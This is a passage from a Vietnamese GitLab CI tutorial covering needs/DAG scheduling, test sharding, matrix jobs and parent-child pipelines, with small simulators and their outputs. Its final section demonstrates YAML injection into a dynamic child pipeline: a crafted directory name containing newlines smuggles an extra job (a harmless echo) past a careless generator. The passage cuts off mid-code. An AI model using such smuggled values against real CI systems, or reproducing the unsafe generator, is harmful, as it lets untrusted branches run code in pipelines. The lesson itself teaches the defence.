<pre><code class="language-javascript">// Bộ mô phỏng nhỏ cho stages + needs. KHÔNG phải GitLab, không có runner thật.
import fs from 'node:fs';
import yaml from 'js-yaml';

export const DONG_DAU = 'MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (stages, needs)';
const KHOA_CHUNG = ['stages', 'default', 'variables', 'workflow', 'include'];

export function doc(tep) {
  const y = yaml.load(fs.readFileSync(new URL(tep, import.meta.url), 'utf8'));
  const jobs = Object.entries(y).filter(([ten]) =&gt; !KHOA_CHUNG.includes(ten) &amp;&amp; !ten.startsWith('.'));
  return { stages: y.stages, jobs: Object.fromEntries(jobs) };
}

// Job phải chờ ai? Có needs: đúng những job nêu tên. Không có: mọi job ở các stage trước.
export function phaiCho({ stages, jobs }, ten, dungNeeds) {
  const job = jobs[ten];
  if (dungNeeds &amp;&amp; job.needs) return job.needs.map((n) =&gt; (typeof n === 'string' ? n : n.job));
  const bac = stages.indexOf(job.stage);
  return Object.keys(jobs).filter((t) =&gt; stages.indexOf(jobs[t].stage) &lt; bac);
}

export function lich(ci, phut, { dungNeeds = true, cho = Infinity, hong = [] } = {}) {
  const kq = {};
  const chuaXet = new Set(Object.keys(ci.jobs));
  let dangChay = [];
  let gio = 0;
  while (chuaXet.size || dangChay.length) {
    for (const ten of [...chuaXet]) {
      const truoc = phaiCho(ci, ten, dungNeeds);
      if (truoc.some((t) =&gt; !ci.jobs[t])) throw new Error(&#96;&#36;{ten} cần một job không có trong pipeline&#96;);
      if (!truoc.every((t) =&gt; kq[t]?.xong !== undefined)) continue;
      if (truoc.some((t) =&gt; kq[t].trangThai !== 'xanh')) {
        kq[ten] = { xong: gio, trangThai: 'bỏ qua' };
        chuaXet.delete(ten);
      } else if (dangChay.length &lt; cho) {
        kq[ten] = { batDau: gio, trangThai: 'đang chạy' };
        dangChay.push({ ten, het: gio + phut[ten] });
        chuaXet.delete(ten);
      }
    }
    if (!dangChay.length) {
      if (chuaXet.size &amp;&amp; [...chuaXet].every((t) =&gt; phaiCho(ci, t, dungNeeds).some((n) =&gt; chuaXet.has(n)))) {
        throw new Error('các job chờ nhau thành vòng');
      }
      continue;
    }
    gio = Math.min(...dangChay.map((d) =&gt; d.het));
    for (const d of dangChay.filter((d) =&gt; d.het === gio)) {
      Object.assign(kq[d.ten], { xong: gio, trangThai: hong.includes(d.ten) ? 'ĐỎ' : 'xanh' });
    }
    dangChay = dangChay.filter((d) =&gt; d.het !== gio);
  }
  return kq;
}

export const tong = (kq) =&gt; Math.max(...Object.values(kq).map((v) =&gt; v.xong));</code></pre>
<p>Và chương trình <code>01-lich.mjs</code>:</p>
<pre><code class="language-javascript">// MÔ PHỎNG: cùng một tệp, chỉ theo stages so với có needs. Chạy: node 01-lich.mjs
import fs from 'node:fs';
import { DONG_DAU, doc, lich, tong, phaiCho } from './mo-phong.mjs';

const ci = doc('./dag.gitlab-ci.yml');
const phut = JSON.parse(fs.readFileSync(new URL('./phut.json', import.meta.url), 'utf8'));

console.log(DONG_DAU);
console.log('Thời lượng từng job là GIẢ ĐỊNH (phut.json), đơn vị phút.&#92;n');

const cu = lich(ci, phut, { dungNeeds: false });
const moi = lich(ci, phut);
const khung = (v) =&gt; &#96;&#36;{String(v.batDau).padStart(2)} → &#36;{String(v.xong).padStart(2)}&#96;;
console.log('job          chỉ stages   có needs');
for (const t of Object.keys(ci.jobs)) console.log(&#96;&#36;{t.padEnd(12)} &#36;{khung(cu[t])}      &#36;{khung(moi[t])}&#96;);
console.log(&#96;tổng         &#36;{tong(cu)} phút      &#36;{tong(moi)} phút&#96;);

// Đường tới hạn: lần ngược từ job xong muộn nhất, luôn chọn job cha xong muộn nhất.
let t = Object.keys(moi).sort((a, b) =&gt; moi[b].xong - moi[a].xong)[0];
const duong = [t];
while (phaiCho(ci, t, true).length) {
  t = phaiCho(ci, t, true).sort((a, b) =&gt; moi[b].xong - moi[a].xong)[0];
  duong.unshift(t);
}
console.log(&#96;&#92;nđường tới hạn: &#36;{duong.map((d) =&gt; &#96;&#36;{d}(&#36;{phut[d]})&#96;).join(' → ')}&#96;);

console.log('&#92;nsố chỗ chạy cùng lúc   chỉ stages   có needs');
for (const cho of [1, 2, 3, Infinity]) {
  const a = tong(lich(ci, phut, { dungNeeds: false, cho }));
  const b = tong(lich(ci, phut, { cho }));
  console.log(&#96;&#36;{String(cho === Infinity ? 'không giới hạn' : cho).padEnd(22)} &#36;{String(a).padEnd(12)} &#36;{b}&#96;);
}</code></pre>
<p>Trong <code>jgc-lab/b71</code> chạy <code>node 01-lich.mjs</code>. Output trên máy soạn (macOS arm64, Node 26.8.1):</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (stages, needs)
Thời lượng từng job là GIẢ ĐỊNH (phut.json), đơn vị phút.

job          chỉ stages   có needs
lint          0 →  1       0 →  1
test-api      0 →  2       0 →  2
test-web      0 →  7       0 →  7
build-api     7 → 13       2 →  8
build-web     7 → 10       7 → 10
smoke-api    13 → 15       8 → 10
e2e-web      13 → 17      10 → 14
deploy-thu   17 → 18      14 → 15
tổng         18 phút      15 phút

đường tới hạn: test-web(7) → build-web(3) → e2e-web(4) → deploy-thu(1)

số chỗ chạy cùng lúc   chỉ stages   có needs
1                      26           26
2                      19           16
3                      18           15
không giới hạn         18           15</div>
<p>Đọc ba cụm.</p>
<ul>
<li><strong>Bảng đầu.</strong> <code>build-api</code> bắt đầu ở phút 2 thay vì phút 7. Cả pipeline từ 18 còn 15 phút <em>với bộ số giả định này</em>.</li>
<li><strong>Đường tới hạn</strong> (chuỗi phụ thuộc dài nhất): test-web → build-web → e2e-web → deploy-thu, cộng lại đúng 15. Muốn nhanh hơn nữa phải rút một mắt xích trên chuỗi này, thường là <code>test-web</code>. Tối ưu <code>test-api</code> không làm tổng giảm phút nào.</li>
<li><strong>Bảng cuối.</strong> Chỉ có một chỗ chạy thì cả hai kiểu đều 26 phút. DAG không tạo ra máy. Nó chỉ giúp khi có máy rảnh mà job đang bị cửa stage chặn.</li>
</ul>
<p>Mô phỏng bỏ qua: thời gian chờ runner nhận việc, kéo ảnh, lấy mã, <code>allow_failure</code>, <code>rules</code>, job bấm tay, và cách GitLab thật chọn job khi hết chỗ (ở đây lấy theo thứ tự trong tệp).</p>

<h3>Chạy thử từng bước 2: needs thiếu một tên, bản hỏng lên thẳng</h3>
<p>Đây là phần quan trọng nhất của bài. Người ta thấy <code>deploy-thu</code> phải chờ <code>e2e-web</code> lâu, bèn xoá tên đó khỏi <code>needs</code> cho "nhanh". Chương trình <code>02-hong.mjs</code> cho <code>e2e-web</code> hỏng và xem chuyện gì xảy ra:</p>
<pre><code class="language-javascript">// MÔ PHỎNG: e2e-web hỏng, job deploy có còn chạy không? Chạy: node 02-hong.mjs
import fs from 'node:fs';
import { DONG_DAU, doc, lich } from './mo-phong.mjs';

const phut = JSON.parse(fs.readFileSync(new URL('./phut.json', import.meta.url), 'utf8'));
console.log(DONG_DAU);

function thu(tieuDe, sua, tuyChon) {
  const ci = doc('./dag.gitlab-ci.yml');
  sua(ci.jobs);
  const kq = lich(ci, phut, { hong: ['e2e-web'], ...tuyChon });
  const d = kq['deploy-thu'];
  const cau = d.trangThai === 'bỏ qua' ? 'KHÔNG chạy' : &#96;ĐÃ chạy, phút &#36;{d.batDau} → &#36;{d.xong}&#96;;
  console.log(&#96;&#92;n== &#36;{tieuDe}&#96;);
  console.log(&#96;e2e-web: &#36;{kq['e2e-web'].trangThai} ở phút &#36;{kq['e2e-web'].xong}&#96;);
  console.log(&#96;deploy-thu: &#36;{cau}&#96;);
}

thu('A. chỉ stages', () =&gt; {}, { dungNeeds: false });
thu('B. needs đủ: [smoke-api, e2e-web]', () =&gt; {});
thu('C. "tối ưu" vội: needs chỉ còn [smoke-api]', (j) =&gt; { j['deploy-thu'].needs = ['smoke-api']; });</code></pre>
<p>Chạy <code>node 02-hong.mjs</code>:</p>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (stages, needs)

== A. chỉ stages
e2e-web: ĐỎ ở phút 17
deploy-thu: KHÔNG chạy

== B. needs đủ: [smoke-api, e2e-web]
e2e-web: ĐỎ ở phút 14
deploy-thu: KHÔNG chạy

== C. "tối ưu" vội: needs chỉ còn [smoke-api]
e2e-web: ĐỎ ở phút 14
deploy-thu: ĐÃ chạy, phút 10 → 11</div>
<p>Trường hợp C: bản deploy xong ở phút 11, còn phép thử báo đỏ ở phút 14. Pipeline cuối cùng vẫn đỏ, nhưng đỏ <em>sau khi đã deploy</em>. Với stages thì cửa giữa hai chặng chặn giúp bạn. Với needs, hàng rào là danh sách bạn tự viết.</p>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "deploy chỉ cần build, kể thêm test làm gì cho chậm".</strong> Job có <code>needs</code> không nhìn các job nó không kể tên, kể cả khi chúng đang đỏ ở stage trước. Cách tránh: job deploy phải có đường mũi tên (trực tiếp hoặc qua job trung gian) từ <em>mọi</em> phép kiểm bắt buộc. Khi review một thay đổi vào <code>needs</code>, hỏi: "xoá tên này thì lớp kiểm nào hết tác dụng?".</p><p>Có mũi tên vẫn chưa chắc được bảo vệ. Deploy vẫn chạy nếu: (1) phép kiểm có <code>allow_failure: true</code> và bị đỏ; (2) job trung gian đặt <code>when: always</code>, nên nó chạy và xanh dù phép kiểm phía trước đỏ; (3) phép kiểm được cần với <code>optional: true</code> và bị <code>rules</code> loại khỏi pipeline. Vì vậy hãy soát cả ba chỗ này trên đường đi, và không dùng <code>optional: true</code> cho phép kiểm bắt buộc trước deploy.</p></div>
<p>Ở cuongthai.com đã có một bài học cùng họ: ngày 18/08/2026, ảnh backend build xanh, đẩy xanh, tráo xanh, rồi backend khởi động lại liên tục và API trả 502 khoảng bảy phút. "Build xanh" không phải "ảnh chạy được". Vì thế mũi tên vào deploy nên đi qua một phép <em>chạy thử</em> chứ không chỉ qua build.</p>

<h3>parallel: một job, nhiều bản sao</h3>
<p><code>parallel: 3</code> bảo GitLab tạo ba job tên <code>ten-job 1/3</code>, <code>2/3</code>, <code>3/3</code> (giá trị từ 1 tới 200). Mỗi job nhận hai biến: <code>CI_NODE_INDEX</code> (tôi là bản số mấy) và <code>CI_NODE_TOTAL</code> (có tất cả mấy bản). GitLab <em>không</em> tự chia việc. Ba bản chạy cùng một <code>script</code>.</p>
<p>Chia test là <strong>sharding</strong> (cắt bộ test thành phần). Node có sẵn cờ <code>--test-shard=i/n</code>. Trong job bạn viết <code>node --test --test-shard=$CI_NODE_INDEX/$CI_NODE_TOTAL</code>. Phần này chạy thật được ở máy bạn: tạo thư mục <code>chia/test</code> trong <code>b71</code> với vài tệp <code>*.test.mjs</code> (máy soạn dùng 5 tệp, tổng 9 ca rỗng: <code>dat-phong</code> 2, <code>thiet-bi</code> 3, <code>iot</code> 1, <code>tro-ly</code> 2, <code>dang-nhap</code> 1). Một tệp mẫu, <code>chia/test/thiet-bi.test.mjs</code>:</p>
<pre><code class="language-javascript">import { test } from 'node:test';
test('thiet-bi: ca 1', () =&gt; {});
test('thiet-bi: ca 2', () =&gt; {});
test('thiet-bi: ca 3', () =&gt; {});</code></pre>
<p>Rồi chạy <code>04-chia-test.mjs</code>:</p>
<pre><code class="language-javascript">// CHẠY THẬT node --test --test-shard. Biến CI_NODE_INDEX/CI_NODE_TOTAL do chương trình này
// đặt, thay cho GitLab (với parallel: 3 thì GitLab đặt giúp). Chạy: node 04-chia-test.mjs
import fs from 'node:fs';
import { execFileSync } from 'node:child_process';

const thuMuc = new URL('./chia/', import.meta.url);
const tep = fs.readdirSync(new URL('test/', thuMuc)).sort().map((t) =&gt; &#96;test/&#36;{t}&#96;);
const chay = (them) =&gt; {
  const ra = execFileSync(process.execPath, ['--test', '--test-reporter=spec', ...them, ...tep],
    { cwd: thuMuc, encoding: 'utf8' });
  return ra.split('&#92;n').filter((d) =&gt; d.startsWith('✔')).map((d) =&gt; d.replace(/^✔ (.*) &#92;(.*&#92;)$/, '$1'));
};

console.log(&#96;cả bộ: &#36;{tep.length} tệp, &#36;{chay([]).length} ca test&#96;);

console.log('&#92;nparallel: 3 mà QUÊN chia — ba job cùng chạy một lệnh:');
let cong = 0;
for (let i = 1; i &lt;= 3; i++) cong += chay([]).length;
console.log(&#96;  tổng số ca đã chạy: &#36;{cong}&#96;);

console.log('&#92;nparallel: 3 và dùng --test-shard=$CI_NODE_INDEX/$CI_NODE_TOTAL:');
const tatCa = [];
for (let i = 1; i &lt;= 3; i++) {
  const env = { CI_NODE_INDEX: String(i), CI_NODE_TOTAL: '3' };
  const ds = chay([&#96;--test-shard=&#36;{env.CI_NODE_INDEX}/&#36;{env.CI_NODE_TOTAL}&#96;]);
  tatCa.push(...ds);
  const nhom = [...new Set(ds.map((d) =&gt; d.split(':')[0]))];
  console.log(&#96;  job &#36;{i}/3: &#36;{ds.length} ca — &#36;{nhom.join(', ')}&#96;);
}
console.log(&#96;  gộp lại: &#36;{tatCa.length} ca, trùng nhau: &#36;{tatCa.length - new Set(tatCa).size}&#96;);</code></pre>
<div class="out">cả bộ: 5 tệp, 9 ca test

parallel: 3 mà QUÊN chia — ba job cùng chạy một lệnh:
  tổng số ca đã chạy: 27

parallel: 3 và dùng --test-shard=$CI_NODE_INDEX/$CI_NODE_TOTAL:
  job 1/3: 4 ca — dang-nhap, thiet-bi
  job 2/3: 4 ca — dat-phong, tro-ly
  job 3/3: 1 ca — iot
  gộp lại: 9 ca, trùng nhau: 0</div>
<p>Quên cờ chia thì tốn gấp ba máy mà không nhanh hơn: 27 lượt chạy cho 9 ca. Chia đúng thì đủ 9, không trùng. Để ý job 3 chỉ có một ca: Node chia theo <em>tệp</em>, không theo thời gian, nên các phần có thể lệch nhau.</p>
<div class="callout warn"><p>Test dùng chung một cơ sở dữ liệu hay một cổng có thể chạy lần lượt thì xanh, chia ra chạy song song thì đỏ. Mỗi bản cần dữ liệu riêng. Service container (cơ sở dữ liệu tạm cạnh job) học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-7-5-services-lich">bài 7.5</a>.</p></div>

<h3>parallel:matrix: nhân theo trục, và nối 1 với 1</h3>
<p><code>parallel:matrix</code> (ma trận) cho mỗi bản sao một bộ biến khác nhau. Liên tưởng: bảng đặt đồng phục "cỡ × màu", mỗi ô là một chiếc áo. Biến trong ma trận thành biến môi trường của job, và dùng được cả trong <code>image</code>, <code>tags</code>. Tên job sinh ra có dạng <code>build-dich-vu: [api, 22]</code>. Tối đa 200 tổ hợp.</p>
<pre><code class="language-yaml">stages: [build, thu]

build-dich-vu:
  stage: build
  image: node:$NODE_VERSION
  parallel:
    matrix:
      - DICH_VU: [api, web, thu-iot]
        NODE_VERSION: ["22", "24"]
  script:
    - echo "build $DICH_VU tren Node $NODE_VERSION"

thu-dich-vu:
  stage: thu
  image: node:$NODE_VERSION
  parallel:
    matrix:
      - DICH_VU: [api, web, thu-iot]
        NODE_VERSION: ["22", "24"]
  needs:
    - job: build-dich-vu
      parallel:
        matrix:
          - DICH_VU: ['$[[ matrix.DICH_VU ]]']
            NODE_VERSION: ['$[[ matrix.NODE_VERSION ]]']
  script:
    - echo "thu $DICH_VU tren Node $NODE_VERSION"</code></pre>
<p>(Tệp này mới được đọc bằng js-yaml và mô phỏng ở dưới, chưa chạy trên GitLab. Muốn thử thật thì dán vào nhánh thử và thêm tag runner của bạn.)</p>
<p>Chú ý khối <code>needs</code> của <code>thu-dich-vu</code>. <code>$[[ matrix.DICH_VU ]]</code> là <strong>matrix expression</strong> (biểu thức ma trận, có từ GitLab 18.6): "lấy đúng giá trị của ô đang xét". Nhờ nó, bản thử của <code>api</code> chỉ chờ bản build của <code>api</code>. Hai điều kiện: dùng trong <code>needs:parallel:matrix</code> thì thứ tự tên biến phải giống job được cần; và biểu thức này chỉ thay giá trị lúc đọc cấu hình, không đọc được biến CI/CD thường.</p>
<pre><code class="language-javascript">// MÔ PHỎNG: parallel:matrix sinh ra những job nào, và mỗi job chờ ai. Chạy: node 03-matrix.mjs
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (parallel:matrix, needs)');
const y = yaml.load(fs.readFileSync(new URL('./matrix.gitlab-ci.yml', import.meta.url), 'utf8'));

// Mỗi mục trong matrix: nhân mọi giá trị với nhau. Nhiều mục: gộp kết quả lại.
const no = (matrix) =&gt; matrix.flatMap((muc) =&gt; Object.entries(muc).reduce(
  (ds, [khoa, gt]) =&gt; ds.flatMap((o) =&gt; [gt].flat().map((v) =&gt; ({ ...o, [khoa]: v }))), [{}]));
const ten = (job, o) =&gt; &#96;&#36;{job}: [&#36;{Object.values(o).join(', ')}]&#96;;

const cha = no(y['build-dich-vu'].parallel.matrix);
const con = no(y['thu-dich-vu'].parallel.matrix);
console.log(&#96;build-dich-vu nở thành &#36;{cha.length} job, thu-dich-vu nở thành &#36;{con.length} job&#92;n&#96;);

console.log('A. needs theo biểu thức matrix (1 chờ đúng 1):');
for (const o of con) console.log(&#96;  &#36;{ten('thu-dich-vu', o)}  chờ  &#36;{ten('build-dich-vu', o)}&#96;);

console.log('&#92;nB. nếu viết needs: [build-dich-vu] (chỉ tên gốc):');
console.log(&#96;  mỗi job thu chờ cả &#36;{cha.length} job build → &#36;{cha.length * con.length} mũi tên thay vì &#36;{con.length}&#96;);

const them = [{ DICH_VU: ['api', 'web', 'thu-iot'], NODE_VERSION: ['22', '24'], MUI_GIO: ['UTC', 'Asia/Tokyo', 'Europe/Berlin'] }];
console.log(&#96;&#92;nC. thêm trục MUI_GIO 3 giá trị: &#36;{no(them).length} job cho MỖI tên job (giới hạn 200)&#96;);</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (parallel:matrix, needs)
build-dich-vu nở thành 6 job, thu-dich-vu nở thành 6 job

A. needs theo biểu thức matrix (1 chờ đúng 1):
  thu-dich-vu: [api, 22]  chờ  build-dich-vu: [api, 22]
  thu-dich-vu: [api, 24]  chờ  build-dich-vu: [api, 24]
  thu-dich-vu: [web, 22]  chờ  build-dich-vu: [web, 22]
  thu-dich-vu: [web, 24]  chờ  build-dich-vu: [web, 24]
  thu-dich-vu: [thu-iot, 22]  chờ  build-dich-vu: [thu-iot, 22]
  thu-dich-vu: [thu-iot, 24]  chờ  build-dich-vu: [thu-iot, 24]

B. nếu viết needs: [build-dich-vu] (chỉ tên gốc):
  mỗi job thu chờ cả 6 job build → 36 mũi tên thay vì 6

C. thêm trục MUI_GIO 3 giá trị: 18 job cho MỖI tên job (giới hạn 200)</div>
<p>Khối B là cái bẫy hay gặp: <code>needs</code> trỏ vào <em>tên gốc</em> của một job song song nghĩa là chờ <strong>tất cả</strong> các bản. Không sai, nhưng DAG thành lại cái cửa stage: <code>web</code> chậm thì bản thử <code>api</code> cũng phải đợi.</p>
<p>GitLab tự host cũ hơn 18.6 không hiểu biểu thức. Khi đó ghi giá trị cụ thể trong <code>needs:parallel:matrix</code> (<code>DICH_VU: [api]</code>) cho từng job, dài hơn nhưng rõ. Ngoài ra <code>optional: true</code> không dùng chung được với <code>needs:parallel:matrix</code>.</p>
<p>Đừng thêm trục cho oai. Khối C cho thấy thêm ba múi giờ là 18 job cho mỗi tên job. Mỗi job tốn một chỗ chạy và một lần kéo ảnh. Ma trận bên Jenkins đã học ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-3-song-song">bài 2.3</a>.</p>

<h3>Pipeline cha–con: chia một tệp lớn thành nhiều pipeline</h3>
<p>Repo gộp nhiều phần (monorepo) thì một tệp CI phình rất nhanh. <strong>Pipeline cha–con</strong> (parent-child): một job đặc biệt dùng khoá <code>trigger</code> (kích hoạt) để tạo một pipeline khác <em>trong cùng project</em>, đọc cấu hình từ tệp khác. Liên tưởng: quản đốc không tự làm, mà phát cho mỗi tổ một phiếu giao việc riêng.</p>
<pre><code class="language-yaml">stages: [kich-hoat, deploy]

api:
  stage: kich-hoat
  trigger:
    include:
      - local: api/ci.yml
    strategy: mirror
  rules:
    - changes: [api/**/*]

web:
  stage: kich-hoat
  trigger:
    include:
      - local: web/ci.yml
    strategy: mirror
  rules:
    - changes: [web/**/*]

deploy-thu:
  stage: deploy
  script:
    - echo "deploy thu"</code></pre>
<p>(Chưa chạy trên GitLab: chỉ đọc bằng js-yaml. <code>api/ci.yml</code> và <code>web/ci.yml</code> là các tệp CI bạn tự đặt trong hai thư mục đó.)</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">pipeline cha</span><span class="lz-v">Job api, web (trigger job). Chúng không chạy trên runner và không có script.</span></div>
<div class="lz-layer"><span class="lz-k">pipeline con api</span><span class="lz-v">Đọc api/ci.yml. Có stages, job, needs của riêng nó.</span></div>
<div class="lz-layer"><span class="lz-k">pipeline con web</span><span class="lz-v">Đọc web/ci.yml. Đỏ hay xanh độc lập với con kia.</span></div>
<div class="lz-layer"><span class="lz-k">quay về cha</span><span class="lz-v">Với strategy: mirror, job trigger mang đúng trạng thái của pipeline con.</span></div>
</div>
<p><code>strategy</code> là chỗ dễ sai nhất. Không khai thì job trigger được đánh dấu thành công ngay khi pipeline con <em>được tạo</em>. Nó không đợi con chạy xong. <code>strategy: mirror</code> (soi gương, có từ GitLab 18.2) chép đúng trạng thái. Bạn sẽ gặp <code>strategy: depend</code> trong tệp cũ; tài liệu nay khuyên dùng <code>mirror</code>.</p>
<pre><code class="language-javascript">// MÔ PHỎNG: job trigger xanh hay đỏ, tuỳ có strategy hay không. Chạy: node 05-trigger.mjs
import fs from 'node:fs';
import yaml from 'js-yaml';

console.log('MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (trigger:strategy)');
const y = yaml.load(fs.readFileSync(new URL('./cha.gitlab-ci.yml', import.meta.url), 'utf8'));
console.log('Giả định: lần push này sửa api/, pipeline con của api có một job test HỎNG.');

for (const strategy of [undefined, y.api.trigger.strategy]) {
  // không strategy: tạo được pipeline con là job trigger xanh. mirror: chép trạng thái con.
  const jobTrigger = strategy === 'mirror' ? 'ĐỎ' : 'xanh';
  console.log(&#96;&#92;nstrategy: &#36;{strategy ?? '(không khai)'}&#96;);
  console.log(&#96;  job api (trigger)  : &#36;{jobTrigger}&#96;);
  console.log(&#96;  deploy-thu         : &#36;{jobTrigger === 'xanh' ? 'CHẠY' : 'không chạy'}&#96;);
}</code></pre>
<div class="out">MÔ PHỎNG (không phải GitLab thật) — quy tắc theo docs.gitlab.com/ci/yaml (trigger:strategy)
Giả định: lần push này sửa api/, pipeline con của api có một job test HỎNG.

strategy: (không khai)
  job api (trigger)  : xanh
  deploy-thu         : CHẠY

strategy: mirror
  job api (trigger)  : ĐỎ
  deploy-thu         : không chạy</div>
<p>Vài giới hạn và chi tiết, theo tài liệu:</p>
<ul>
<li>Con có thể sinh cháu, nhưng sâu tối đa hai tầng pipeline con.</li>
<li>Một cây pipeline mặc định chứa tối đa 1000 pipeline hạ lưu (downstream, tức pipeline bị pipeline khác gọi).</li>
<li><code>trigger:include</code> nhận tối đa ba tệp cấu hình.</li>
<li>Trong pipeline con, <code>$CI_PIPELINE_SOURCE</code> (nguồn tạo pipeline) là <code>parent_pipeline</code>. Cha là pipeline merge request thì job con cần <code>rules</code> dựa trên <code>$CI_MERGE_REQUEST_ID</code>.</li>
<li>Pipeline con không hiện trong danh sách pipeline của project. Mở pipeline cha mới thấy.</li>
<li>Job trigger chỉ dùng được một tập khoá nhỏ: <code>needs</code>, <code>rules</code>, <code>stage</code>, <code>variables</code>, <code>when</code>, <code>parallel</code>, <code>resource_group</code>, <code>environment</code> và vài khoá khác. Không có <code>script</code>.</li>
</ul>
<p><strong>Chuyển tệp từ cha sang con.</strong> Con là pipeline khác, nên không tự có artifact của cha. Truyền mã pipeline cha xuống, rồi job con xin đúng job đó:</p>
<pre><code class="language-yaml">stages: [build, con]

build-api:
  stage: build
  script:
    - echo "ban-$CI_COMMIT_SHORT_SHA" &gt; ban.txt
  artifacts:
    paths: [ban.txt]

api-con:
  stage: con
  needs: [build-api]
  variables:
    PARENT_PIPELINE_ID: $CI_PIPELINE_ID
  trigger:
    include:
      - local: api/ci.yml
    strategy: mirror</code></pre>
<p>Còn đây là nội dung <code>api/ci.yml</code> (tên tệp trong bài là <code>con-nhan.gitlab-ci.yml</code>):</p>
<pre><code class="language-yaml">doc-ban:
  needs:
    - pipeline: $PARENT_PIPELINE_ID
      job: build-api
  script:
    - cat ban.txt</code></pre>
<p>(Hai tệp mới được đọc lại bằng js-yaml, chưa chạy trên GitLab.) Job được cần theo kiểu <code>needs:pipeline:job</code> phải đã thành công, và không dùng cú pháp này trong một job trigger.</p>

<h3>Pipeline đa dự án: gọi sang repo khác</h3>
<p><strong>Multi-project pipeline</strong> (pipeline đa dự án) gọi pipeline của một project khác. Ví dụ đội QA giữ bộ test e2e ở repo riêng:</p>
<pre><code class="language-yaml">stages: [e2e]

goi-e2e:
  stage: e2e
  variables:
    BAN_CAN_THU: $CI_COMMIT_SHORT_SHA
  trigger:
    project: nhom-cua-ban/labflow-e2e
    branch: main
    strategy: mirror</code></pre>
<p>(Chỉ đọc lại bằng js-yaml; <code>nhom-cua-ban/labflow-e2e</code> là tên giả.)</p>
<table>
<thead><tr><th>Câu hỏi</th><th>Cha–con</th><th>Đa dự án</th></tr></thead>
<tbody>
<tr><td>Cấu hình nằm đâu</td><td>Cùng repo</td><td>Repo của project được gọi</td></tr>
<tr><td>Thấy ở đâu</td><td>Trong pipeline cha</td><td>Có trong danh sách pipeline của project được gọi</td></tr>
<tr><td><code>$CI_PIPELINE_SOURCE</code> bên dưới</td><td><code>parent_pipeline</code></td><td><code>pipeline</code></td></tr>
<tr><td>Quyền</td><td>Của project hiện tại</td><td>Người chạy pipeline trên phải có quyền chạy pipeline ở project dưới</td></tr>
<tr><td>Giới hạn độ sâu</td><td>Hai tầng con</td><td>Tài liệu: không giới hạn lồng (các pipeline độc lập)</td></tr>
</tbody>
</table>
<p><strong>Biến đi xuống.</strong> Mặc định biến khai trong YAML được chuyển xuống (<code>trigger:forward:yaml_variables: true</code>), còn biến người ta nhập khi chạy tay thì không (<code>pipeline_variables: false</code>). Bên Jenkins, việc tương tự là bước <code>build</code> và <code>upstream</code> đã gặp ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-2-4-trigger">bài 2.4</a>.</p>

<h3>Pipeline con sinh động, và góc kẻ xấu</h3>
<p>Bạn có thể để một job <em>viết ra</em> tệp YAML rồi cho job sau chạy nó (dynamic child pipeline):</p>
<pre><code class="language-yaml">stages: [sinh, chay]

sinh-cau-hinh:
  stage: sinh
  image: node:22
  script:
    - node ci/sinh-con.mjs api web &gt; con.yml
  artifacts:
    paths: [con.yml]

chay-con:
  stage: chay
  trigger:
    include:
      - artifact: con.yml
        job: sinh-cau-hinh
    strategy: mirror</code></pre>
<p>(Đọc lại bằng js-yaml; <code>ci/sinh-con.mjs</code> là script bạn tự viết, LabFlow mẫu chưa có.) Tiện, nhưng hãy nghĩ như kẻ xấu: trình sinh ghép chữ lấy từ repo (tên thư mục, tên nhánh, nội dung tệp) vào YAML thì người gửi nhánh có thể <em>chèn cả một job mới</em>. Chương trình <code>06-sinh-con.mjs</code> chạy thật <code>git</code> và <code>js-yaml</code> trong repo tạm:</p>
<pre><code class="language-javascript">// CHẠY THẬT git + js-yaml: sinh cấu hình pipeline con từ các thư mục vừa đổi.
// Chạy: node 06-sinh-con.mjs   (tạo repo tạm, xong thì xoá)
import fs from 'node:fs';
import path from 'node:path';
import yaml from 'js-yaml';
import { execFileSync } from 'node:child_process';

const repo = fs.mkdtempSync(path.join(process.cwd(), 'tam-git-'));
const git = (...a) =&gt; execFileSync('git', ['-c', 'user.name=lab', '-c', 'user.email=lab@example.invalid',
  '-c', 'commit.gpgsign=false', ...a], { cwd: repo, encoding: 'utf8' });
const ghi = (tep) =&gt; {
  fs.mkdirSync(path.join(repo, path.dirname(tep)), { recursive: true });
  fs.writeFileSync(path.join(repo, tep), 'x&#92;n');
};
const thuMucDoi = () =&gt; [...new Set(git('diff', '--name-only', '-z', 'HEAD~1', 'HEAD')
  .split('&#92;0').filter((t) =&gt; t.includes('/')).map((t) =&gt; t.split('/')[0]))].sort();

// Cách ẩu: dán tên thư mục thẳng vào chuỗi YAML.
const sinhAu = (ds) =&gt; ds.map((d, i) =&gt; &#96;test-&#36;{i + 1}:&#92;n  script:&#92;n    - npm test --prefix &#36;{d}&#92;n&#96;).join('');
// Cách chặt: chỉ nhận tên đúng khuôn, và để thư viện viết YAML.
const KHUON = /^[a-z][a-z0-9-]{0,30}$/;
const sinhChat = (ds) =&gt; {
  const la = ds.filter((d) =&gt; !KHUON.test(d));
  if (la.length) throw new Error(&#96;tên thư mục lạ: &#36;{JSON.stringify(la[0])}&#96;);
  return yaml.dump(Object.fromEntries(ds.map((d) =&gt; [&#96;test-&#36;{d}&#96;, { script: [&#96;npm test --prefix &#36;{d}&#96;] }])));
};

try {
  git('init', '-q');
  ghi('README.md'); git('add', '-A'); git('commit', '-qm', 'goc');
  ghi('api/a.js'); ghi('web/b.js'); git('add', '-A'); git('commit', '-qm', 'sua api va web');
  console.log(&#96;thư mục đổi: &#36;{thuMucDoi().join(', ')}&#96;);
  console.log('--- con.yml (cách chặt)');
  process.stdout.write(sinhChat(thuMucDoi()));

  // Người ngoài gửi nhánh có một thư mục tên rất lạ (tên có xuống dòng).
  ghi('z&#92;nlen-may-that:&#92;n  script: [echo CHEN-VAO]&#92;n.an:&#92;n  x: 1/c.js');
